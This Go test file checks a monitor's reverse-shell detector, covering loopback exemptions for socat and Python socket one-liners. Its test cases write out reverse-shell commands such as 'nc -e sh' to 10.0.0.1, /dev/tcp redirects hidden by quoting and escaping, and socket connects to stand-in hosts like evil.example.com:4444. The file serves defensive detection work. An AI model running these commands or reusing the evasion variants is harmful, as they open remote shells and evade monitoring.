package monitor

import (
	"fmt"
	"strings"
	"testing"
)

// isLoopbackSocat exempts only a socat that carries exactly two recognized
// addresses with at least one TCP or UDP address among them, every host a
// literal loopback one and every option on the lists: an unlisted option or
// address form, a non-loopback or unreadable address, a listener without a
// loopback bind=, and a command that starts a program keep the alert.
func TestIsLoopbackSocat(t *testing.T) {
	for _, tc := range []struct {
		args    string
		payload bool
		want    bool
	}{
		{"- TCP:127.0.0.1:3000", false, true},
		{"- TCP:127.0.0.1:3000", true, true},
		{"STDIO tcp4-connect:localhost:80", false, true},
		{"tcp6:[::1]:80 -", false, true},
		{"udp:127.0.0.1:53 -", false, true},
		{"TCP-LISTEN:8080,bind=127.0.0.1,fork,reuseaddr TCP:127.0.0.1:3000", false, true},
		{"UNIX-LISTEN:/tmp/s,fork TCP:127.0.0.1:5432", false, true},
		{"-d -v - TCP:127.0.0.1:1", false, true},
		{"-d0 -D -s -g -4 -6 -0 -ls -lh -lu - TCP:127.0.0.1:1", false, true},
		{"-t5 - TCP:127.0.0.1:1", false, true},
		{"-t 0.5 - TCP:127.0.0.1:1", false, true},
		{"- TCP:127.1:5432", false, true},
		{"- TCP:LOCALHOST:80", false, true},
		{"- TCP:127.0.0.1:http", false, true},
		{"- TCP6-CONNECT:[::1]:443", false, true},
		{"- UDP6:[::1]:53", false, true},
		{"TCP-L:80,bind=localhost TCP:127.0.0.1:1", false, true},
		{"TCP-LISTEN:80,bind=::1 TCP:127.0.0.1:1", false, true},
		{"- TCP:127.0.0.1:1,retry=5,forever", false, true},
		{"- TCP:127.0.0.1:1,bind=127.0.0.1", false, true},
		{"- TCP:10.0.0.1:4444", false, false},
		{"TCP-LISTEN:8080,fork TCP:127.0.0.1:1", false, false},
		{"TCP-LISTEN:8080,bind=0.0.0.0 TCP:127.0.0.1:1", false, false},
		{"TCP-LISTEN:8080,bind= TCP:127.0.0.1:1", false, false},
		{"TCP-LISTEN:80,bind=127.0.0.1,bind=10.0.0.1 TCP:127.0.0.1:1", false, false},
		{"- TCP:127.0.0.1.example.com:1", false, false},
		{"- TCP:localhost.example.com:1", false, false},
		{"- TCP:$H:1", false, false},
		{"- TCP:127.0.0.1:1 EXEC:sh", false, false},
		{"- EXEC:sh", false, false},
		{"- SYSTEM:sh", false, false},
		{"- TCP:127.0.0.1:1 TCP:127.0.0.1:2", false, false},
		{"TCP:127.0.0.1:1", false, false},
		{"-", false, false},
		{"", false, false},
		{"-r /tmp/f - TCP:127.0.0.1:1", false, false},
		{"- TCP:127.0.0.1:1,setsockopt-string=1", false, false},
		{"-,setsockopt-string=1 TCP:127.0.0.1:1", false, false},
		{"STDIO,setsockopt-string=1 TCP:127.0.0.1:1", false, false},
		{"- QTOA:127.0.0.1:1", false, false},
		{"- TCP:127.0.0.1:1,mode=0777;evil", false, false},
		{"- TCP:127.0.0.1:80=1", false, false},
		{"TCP-LISTEN:80=1,bind=127.0.0.1 TCP:127.0.0.1:1", false, false},
		{"TCP-LISTEN:80,bind=127.0.0.1", false, false},
		{"- TCP:127.0.0.1:1 -d", false, false},
		{"-t x - TCP:127.0.0.1:1", false, false},
		{"- TCP:127.0.0.1:1!!TCP:127.0.0.1:2", false, false},
		// A quote pair the shell would strip reaches socat bare and is read;
		// a quote that survives into the word (as an argv word carrying
		// socat's own quote pairs does) keeps the alert, and so does a
		// backslash or a $ the word still carries.
		{`- TCP:"127.0.0.1":1`, false, true},
		{`- TCP:\"127.0.0.1\":1`, false, false},
		{`- TCP:127.0.0.1:\\1`, false, false},
		{`- TCP:127.0.0.1:\1`, false, true},
		{"UNIX-LISTEN:/tmp/s,fork UNIX-CONNECT:/tmp/s", false, false},
		{"- OPENSSL:127.0.0.1:443", false, false},
		{"- TCP:0:1", false, false},
		{"- TCP:[::]:1", false, false},
		{"- TCP:127.0.0.1:1 < /dev/null", false, false},
		{"- TCP:127.0.0.1:1 < /dev/null", true, true},
		{"- TCP:127.0.0.1:1 2> /dev/null", true, true},
		{"- TCP:127.0.0.1:1 2>", true, true},
		{"- TCP:127.0.0.1:1 >/tmp/x", true, true},
		{"- TCP:127.0.0.1:1 2>> /tmp/x", true, true},
		{"- 2>/dev/null TCP:127.0.0.1:1", true, true},
		{"2> - TCP:10.0.0.1:1", true, false},
		{"- TCP:127.0.0.1:1 >| /tmp/x", true, true},
		{"- TCP:[::1]:", false, false},
		{"UNIX: TCP:127.0.0.1:1", false, false},
		{"- TCP:127.0.0.1:1,retry", false, false},
		{"- TCP:127.0.0.1:1,fork=0", false, false},
	} {
		if got := isLoopbackSocat(tc.args, 0, tc.payload); got != tc.want {
			t.Errorf("isLoopbackSocat(%q, payload=%v) = %v, want %v",
				tc.args, tc.payload, got, tc.want)
		}
	}
}

// TestLoopbackExemptionScenarios runs whole commands through
// DetectReverseShells: loopback-only dev tooling — a database client, a
// health probe, a port forward — alerts nothing, and everything that can
// reach past this machine keeps its alert: an unbound listener, a remote
// address, an EXEC: address, or a shell payload with an expansion or a
// network path the check cannot read.
func TestLoopbackExemptionScenarios(t *testing.T) {
	so := func(a ...string) []string { return append([]string{"socat"}, a...) }
	sh := func(code string) []string { return []string{"bash", "-c", code} }
	for _, tc := range []struct {
		id   string
		want int
		argv []string
	}{
		// loopback-only dev tooling
		{"socat crnl", 0, so("-", "TCP:127.0.0.1:25,crnl")},
		{"socat crlf", 0, so("-", "TCP:localhost:80,crlf")},
		{"socat ignoreeof", 0, so("STDIN,ignoreeof", "TCP:127.0.0.1:80")},
		{"socat /dev/null probe", 0, so("/dev/null", "TCP:127.0.0.1:5432")},
		{"socat OPEN file", 0, so("-u", "OPEN:/tmp/f", "TCP:127.0.0.1:9000")},
		{"socat shut-none", 0, so("-", "TCP:127.0.0.1:80,shut-none")},
		{"socat connect-timeout", 0, so("-", "TCP:127.0.0.1:80,connect-timeout=2")},
		{"socat mapped v6", 0, so("-", "TCP6:[::ffff:127.0.0.1]:80")},
		{"socat version flag", 0, so("-V")},
		{"herestring", 0, sh(`socat - TCP:127.0.0.1:6379 <<< PING`)},
		{"heredoc", 0, sh("socat - TCP:127.0.0.1:6379 <<EOF\nPING\nEOF")},
		{"line continuation", 0, sh("socat TCP-LISTEN:8080,bind=127.0.0.1,fork \\\n  TCP:127.0.0.1:3000")},
		{"trailing continuation", 0, sh("socat - TCP:127.0.0.1:3000\\\n")},
		{"pipe", 0, sh(`echo PING | socat - TCP:127.0.0.1:6379 | head -1`)},
		{"background log", 0, sh(`socat TCP-LISTEN:8080,bind=127.0.0.1,fork TCP:127.0.0.1:3000 >/tmp/l 2>&1 &`)},
		{"amp redirect", 0, sh(`socat - TCP:127.0.0.1:3000 &>/tmp/x`)},
		{"rw redirect", 0, sh(`socat - TCP:127.0.0.1:3000 <> /tmp/x`)},
		{"wait loop socat", 0, sh(`until socat -u /dev/null TCP:127.0.0.1:5432; do sleep 1; done`)},
		// everything else keeps the alert
		{"socat listener without bind", 1, so("TCP-LISTEN:80", "TCP:127.0.0.1:1")},
		{"socat listener remote bind", 1, so("TCP-LISTEN:8080,bind=10.0.0.1", "TCP:127.0.0.1:1")},
		{"socat three addresses", 1, so("-", "TCP:127.0.0.1:1", "TCP:127.0.0.1:2")},
		{"socat EXEC", 1, so("TCP:127.0.0.1:1", "EXEC:sh")},
		{"socat remote", 1, so("TCP:10.0.0.1:1", "TCP:127.0.0.1:1")},
		{"redirect hides address", 1, sh(`socat - 2>&1 TCP:10.0.0.1:4444`)},
		{"remote after redirect", 1, sh(`socat - >/tmp/x TCP:10.0.0.1:4444`)},
		{"/dev/tcp redirect", 1, sh(`socat - TCP:127.0.0.1:1 > /dev/tcp/10.0.0.1/4444`)},
		{"remote process substitution", 1, sh(`socat - TCP:127.0.0.1:1 > >(nc -e sh 10.0.0.1 1)`)},
		{"substitution in a redirect target", 1, sh(`socat - TCP:127.0.0.1:1 > "$(nc -e sh 10.0.0.1 1)"`)},
		{"substitution in a here-document", 1, sh("socat - TCP:127.0.0.1:1 <<EOF\n$(nc -e sh 10.0.0.1 1)\nEOF")},
		{"substitution in an assignment", 1, sh(`X="$(nc -e sh 10.0.0.1 1)" socat - TCP:127.0.0.1:1`)},
		{"assignment in front", 1, sh(`X=1 socat - TCP:127.0.0.1:1`)},
		{"env option", 1, sh(`env -i socat - TCP:127.0.0.1:1`)},
		{"backtick inside an address", 1, sh("socat TCP:127.0.0.1:1 TCP-LISTEN:80,bind=127.0.0.1`cat /tmp/o`")},
		{"substitution around a nested payload", 1, sh(`echo "$(date)"; eval 'socat - TCP:127.0.0.1:1'`)},
		{"variable redirect target", 1, sh(`D=/dev; socat - TCP:127.0.0.1:1 <>$D/tcp/10.0.0.1/4444 >&0`)},
		{"variable redirect to a file", 1, sh(`socat - TCP:127.0.0.1:1 > "$OUT"`)},
		{"herestring variable", 1, sh(`socat - TCP:127.0.0.1:6379 <<< "$MSG"`)},
		{"exit code after socat", 1, sh(`socat - TCP:127.0.0.1:1; echo $?`)},
		{"quoted tcp path", 1, sh(`socat - TCP:127.0.0.1:1 <>/dev/t"c"p/10.0.0.1/4444`)},
		{"escaped tcp path", 1, sh(`socat - TCP:127.0.0.1:1 <>/dev/tc\p/10.0.0.1/4444`)},
		{"dollar-quoted tcp path", 1, sh(`socat - TCP:127.0.0.1:1 <>$'/dev/\x74cp/10.0.0.1/4444'`)},
		{"quoted udp path", 1, sh(`socat - TCP:127.0.0.1:1 <>/dev/u'd'p/10.0.0.1/53`)},
		{"split tcp path", 1, sh("socat - TCP:127.0.0.1:1 <>/dev/tc\\\np/10.0.0.1/4444")},
		{"variable exec redirect", 1, sh(`D=/dev; exec 3<>$D/tcp/10.0.0.1/4444; socat - TCP:127.0.0.1:1 <&3 >&3`)},
		{"quoted exec redirect", 1, sh(`exec 3<>/dev/t"c"p/10.0.0.1/4444; socat - TCP:127.0.0.1:1 <&3 >&3`)},
		{"comment with an apostrophe", 1, sh("# it's a relay\nexec 3<>/dev/t\"c\"p/10.0.0.1/4444; socat - TCP:127.0.0.1:1 <&3 >&3")},
		{"nested payload names a tcp path", 1, sh(`socat - TCP:127.0.0.1:1 | sh -c 'cat >/dev/t"c"p/10.0.0.1/4444'`)},
		{"redirection operator as a socat argument", 1, so("-", "TCP:127.0.0.1:1", "<", "/dev/null")},
		{"another program with loopback addresses", 1, sh(`powershell - TCP:127.0.0.1:1`)},
	} {
		if got := len(DetectReverseShells([]Process{argvProcess(tc.argv[0], tc.argv...)})); got != tc.want {
			t.Errorf("%s: got %d alerts, want %d (%q)", tc.id, got, tc.want, tc.argv)
		}
	}
}

// isLoopbackPython reads the addresses a Python one-liner shows: a literal in
// an address position (the one that opens a socket tuple, the value of `host=`
// or `address=`, the first argument of a call that takes a host), the host of a
// URL with or without a port, a host:port endpoint anywhere in the line, and a
// literal that reads as host bytes. Every one of them must be a literal
// loopback host, so a remote name or IP in one of those forms, a wildcard bind
// (0.0.0.0, ::, an empty host), an address that does not read as a host, and
// showing no address at all all answer false. A bare word outside an address
// position is not read: it cannot be told from a printed label.
func TestIsLoopbackPython(t *testing.T) {
	socket := func(addr string) string {
		return `python3 -c import socket; s=socket.socket(); s.connect(` + addr + `)`
	}
	probe := func(rest string) string {
		return `python3 -c import socket; s=socket.socket(); s.connect(("127.0.0.1",8000)); ` + rest
	}
	for _, tc := range []struct {
		cmd  string
		want bool
	}{
		{socket(`("127.0.0.1",8000)`), true},
		{socket(`('localhost', 8000)`), true},
		{socket(`("::1",8000)`), true},
		{socket(`("[::1]",8000)`), true},
		{socket(`("127.1",5432)`), true},
		{socket(`("127.0.0.1:8000")`), true},
		{`python3 -c import socket; print(socket.socket().connect_ex(("localhost",3000))) # 127.0.0.1:3000`, true},
		{`python3 -c import socket; s=socket.socket(); s.connect(("127.0.0.1",8000)); t.connect(("localhost",5432))`, true},
		{`python3 -c import socket; s=socket.socket(); s.connect(("127.0.0.1",8000)); open("config.json")`, true},
		// A URL shows a host with or without a port, and localhost and ::1 need
		// no dot to be read as one.
		{probe(`urlopen("http://localhost:3000/health")`), true},
		{probe(`urlopen("http://localhost/")`), true},
		{probe(`urlopen("http://[::1]:3000/health")`), true},
		{probe(`urlopen("http://127.0.0.1:/x")`), true},
		{probe(`urlopen("http://127.0.0.1:8000/api", timeout=5)`), true},
		{socket(`("http://localhost:3000/x",1)`), true},
		{socket(`("http://localhost/x",1)`), true},
		// A literal that labels a value or names a file is no address, so it
		// does not hide the loopback one next to it.
		{probe(`print("open:", s)`), true},
		{probe(`print("ok", 1)`), true},
		{probe(`print("README.md:", 12)`), true},
		{probe(`print("README.md:12")`), true},
		{probe(`print("".join(["127.0.0.1","8000"]))`), true},
		// A host the code keeps in a variable is still the host it shows.
		{`python3 -c import socket; s=socket.socket(); h="localhost"; s.connect((h,8000))`, true},
		{socket(`("10.0.0.1",4444)`), false},
		{`python3 -c import socket; s=socket.socket(); s.connect(("127.0.0.1",8000)); r.connect(("evil.example.com",4444))`, false},
		{`python3 -c import socket; s=socket.socket()`, false},
		{socket(`(h,p)`), false},
		{socket(`(os.environ["rhost"],4444)`), false},
		{`python3 -c import socket; s=socket.socket(); s.bind(("0.0.0.0",31337))`, false},
		{`python3 -c import socket; s=socket.socket(); s.bind(("::",8000))`, false},
		{`python3 -c import socket; s=socket.socket(); s.bind(("",8000))`, false},
		{`python3 -c import socket; s=socket.socket(); s.bind(("",8000)); s.connect(("127.0.0.1",8000))`, false},
		{socket(`f(port=80,host="")`), false},
		{socket(`("127.0.0.1.evil.com",1)`), false},
		{socket(`("localhost.example.com",1)`), false},
		{socket(`("127.0.0.256",1)`), false},
		{socket(`("evil.com:4444")`), false},
		// In an address position a remote host is read whatever it looks like:
		// a name without a dot, a name whose last label is a source extension,
		// a decimal address, an IPv6 zone, a name no pattern calls host bytes.
		{probe(`urlopen("http://evil.example.com/x")`), false},
		{probe(`urlopen('https://10.0.0.5/x')`), false},
		{probe(`urlopen("http://127.0.0.1:8000/"); urlopen("https://example.com/")`), false},
		{socket(`("attacker",4444)`), false},
		{socket(`("db",5432)`), false},
		{probe(`socket.create_connection(("db",5432))`), false},
		{probe(`r.connect_ex(("db",5432))`), false},
		{socket(`("evil.sh",4444)`), false},
		{socket(`("docs.rs",443)`), false},
		{socket(`("167772161",4444)`), false},
		{socket(`("fe80::1%eth0",4444)`), false},
		{socket(`("évil.com",4444)`), false},
		{socket(`("<broadcast>",80)`), false},
		{probe(`r.connect("evil.sh:4444")`), false},
		{probe(`print("see 10.0.0.9:4444")`), false},
		// A bare word outside an address position is not read as a host: it
		// cannot be told from a printed label. A line whose only address is one
		// of these shows no address and keeps CRITICAL; next to a loopback one
		// it reads as this machine only, which is the rest this check makes.
		{probe(`smtplib.SMTP("attacker",25)`), true},
		{probe(`ftplib.FTP("attacker")`), true},
		{probe(`socket.gethostbyname_ex("attacker")`), true},
		{probe(`r.connect(("""attacker""",4444))`), true},
		{probe(`{"host":"attacker"}`), true},
		// An unclear literal is no proof of a loopback address either.
		{probe(`print("a:b")`), false},
		{probe(`print("1.0")`), false},
		{probe(`print("...")`), false},
		// An empty string is an address only where an address is expected:
		// `print("")` prints nothing, `bind(("", 8000))` listens everywhere.
		{probe(`print("")`), true},
		{probe(`print(1, end="")`), true},
		// A literal that opens a tuple names an address whatever it holds, and a
		// tuple is a `(` that is not calling something: the same literal after a
		// call name is a printed argument, and `sendto`'s first argument is the
		// data, not the address.
		{probe(`s.sendto("hello".encode(),("127.0.0.1",8125))`), true},
		{probe(`s.sendto(b"x",("127.0.0.1",8125))`), true},
		{probe(`s.sendto("hello".encode(),("evil.sh",53))`), false},
		{probe(`a=("127.0.0.1",8000); r.connect(a)`), true},
		{probe(`a=("attacker",4444); r.connect(a)`), false},
		{probe(`r.connect((b"attacker",4444))`), false},
		{probe(`r.connect(("127.0.0.1:8000", 1))`), true},
		{probe(`s.bind(("127.0.0.1",80))`), true},
		{probe(`s.bind(("attacker",80))`), false},
		// A Unix socket address crosses no network: a literal that starts where
		// a path starts names no host, in a call or in a tuple.
		{probe(`s.connect("/tmp/x.sock")`), true},
		{probe(`s.bind("/tmp/s.sock")`), true},
		{probe(`s.bind(("/tmp/s.sock",1))`), true},
		// A parenthesised value is not a tuple until a comma makes one, so a
		// printed file name stays a file name.
		{probe(`print(("evil.sh"))`), true},
		// A literal right after the `(` of a socket call is an address too, and
		// each of these calls is read on its own name.
		{probe(`s.connect_ex("evil.sh:4444")`), false},
		{probe(`s.bind("evil.sh:8000")`), false},
		{probe(`socket.create_connection("evil.sh:8000")`), false},
		{probe(`socket.create_server("attacker",8000)`), false},
		// The value of `host=` or `address=`, and the first argument of a call
		// that takes a bare host, name an address too.
		{probe(`redis.Redis(host="127.0.0.1",port=6379)`), true},
		{probe(`redis.Redis(host="attacker",port=6379)`), false},
		{probe(`socket.create_connection(address=("127.0.0.1",8000))`), true},
		{probe(`socket.create_connection(address=("attacker",4444))`), false},
		{probe(`s.connect(address="evil.sh:4444")`), false},
		{probe(`http.client.HTTPConnection("localhost",8000)`), true},
		{probe(`http.client.HTTPConnection("attacker",4444)`), false},
		{probe(`http.client.HTTPSConnection("attacker",443)`), false},
		{probe(`asyncio.open_connection("attacker",4444)`), false},
		{probe(`socket.getaddrinfo("127.0.0.1",8000)`), true},
		{probe(`socket.getaddrinfo("attacker",8000)`), false},
		{probe(`socket.gethostbyname("attacker")`), false},
		// A URL gives its host: credentials come before it, and a colon with
		// nothing after it is an empty port, not a label.
		{probe(`urlopen("http://user@localhost/x")`), true},
		{probe(`urlopen("http://127.0.0.1@evil.example.com/x")`), false},
		{probe(`urlopen("http://localhost:80@evil.example.com/x")`), false},
		{probe(`urlopen("http://evil.example.com:/x")`), false},
		{probe(`urlopen("http://[::1]:3000/health")`), true},
		{probe(`urlopen("http://127.0.0.1:/x")`), true},
	} {
		// The scanner is given the line as the detector reads it: lower-cased.
		if got := isLoopbackPython(strings.ToLower(tc.cmd)); got != tc.want {
			t.Errorf("isLoopbackPython(%q) = %v, want %v", tc.cmd, got, tc.want)
		}
	}
}

// isLoopbackPython reads the addresses through the quoting a wrapper puts on
// them: an agent's shell re-quotes the command it evals, and a reader that only
// saw the raw bytes would find a wildcard bind where the address is.
func TestIsLoopbackPythonQuoted(t *testing.T) {
	const inner = `python3 -c "import socket; s=socket.socket(); print(s.connect_ex(%s127.0.0.1%s,8000))"`
	for _, tc := range []struct {
		id  string
		cmd string
	}{
		{"double quotes", fmt.Sprintf(inner, `"`, `"`)},
		{"single quotes", fmt.Sprintf(inner, `'`, `'`)},
		{"escaped double quotes", fmt.Sprintf(inner, `\"`, `\"`)},
		{"escaped single quotes", fmt.Sprintf(inner, `\'`, `\'`)},
		{"shell single-quote splice", fmt.Sprintf(inner, `'"'"'`, `'"'"'`)},
		{"shell backslash splice", fmt.Sprintf(inner, `'\''`, `'\''`)},
	} {
		for _, wrap := range []string{
			`bash -c %s`,
			`bash -c eval %s`,
			`bash -c source /tmp/snap.sh 2>/dev/null || true && eval %s < /dev/null && pwd -P >| /tmp/cwd`,
		} {
			cmd := strings.ToLower(fmt.Sprintf(wrap, tc.cmd))
			if !isLoopbackPython(cmd) {
				t.Errorf("%s inside %s: isLoopbackPython = false, want true", tc.id, wrap)
			}
		}
	}
}
